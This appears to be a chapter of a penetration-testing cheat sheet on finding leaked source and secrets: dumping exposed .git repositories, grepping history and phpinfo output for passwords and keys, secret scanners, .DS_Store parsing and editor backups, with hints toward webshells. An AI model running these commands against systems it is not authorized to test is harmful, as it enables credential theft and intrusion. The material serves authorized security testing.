# 4. Source and file leaks

[← Index](README.md)

- [Exposed .git](#exposed-git)
- [Secret scanners](#secret-scanners)
- [.DS_Store](#ds_store)
- [Editor leftovers](#editor-leftovers)
- [phpinfo()](#phpinfo)

---

## Exposed .git

Confirm with a file every repo has (case matters: `HEAD`, not `head`), then dump the whole history:

```bash
curl -i $URL/.git/HEAD                 # 200 + "ref: refs/heads/..." = exposed (works even with listing off)
pipx install git-dumper                # not in Kali apt
git-dumper $URL/.git/ ./repo && cd repo
git log --oneline --all                # --all: other branches hide secrets too
git branch -a
git show <hash>                        # red "-" = removed, green "+" = added
git log -p --all | grep -iE 'pass|key|token|secret'
```

- Read commit messages like a detective: "fix: move credentials…" points at the commit *before* it.
- Deleted ≠ gone: the history keeps it.

## Secret scanners

Big repos: let a scanner do the first pass.

```bash
gitleaks git ./repo -v                 # whole history
trufflehog git file://./repo           # VERIFIES keys against the real service → only if the rules of engagement allow it
trufflehog git file://./repo --no-verification
trufflehog filesystem /path            # already on a box: scan folders, not just repos
```

Scanners catch machine-looking secrets (`ghp_…`, `AKIA…`). Human passwords (`Winter2024!`) slip through → still read `git log -p` yourself.

## .DS_Store

macOS Finder leaves one in every folder it opens (its "note in the drawer"). It lists the **file names** in that folder, so it beats a 403 with no listing.

```bash
curl -s -o ds $URL/dir/.DS_Store && file ds
strings -e b ds | sort -u          # names are UTF-16 big-endian; plain strings misses them
```

- Names listed there are **siblings** of `.DS_Store` (`$URL/dir/config_old.bak`).
- Repeat for every sub-folder it names. Automated: `ds_store_exp`, `DS_Walk`.
- Hints that one may exist: anything saying the site was uploaded "from a Mac".

## Editor leftovers

Someone edited a file directly on the server and the editor left a copy (`config.php~`, `config.php.save`, `.config.php.swp`).
Table and fuzz command: [Backups](03-web-fuzzing.md#backups).

## phpinfo()

Try `/info.php`, `/phpinfo.php`, `/test.php`:

```bash
curl -s $URL/info.php | html2text | grep -iE 'DOCUMENT_ROOT|disable_functions|allow_url_include|_KEY|PASS|SECRET'
```

- `DOCUMENT_ROOT` = where an uploaded file must land to execute.
- `disable_functions` = which webshell functions won't work (look for the ones they forgot).
- Environment variables = loot.
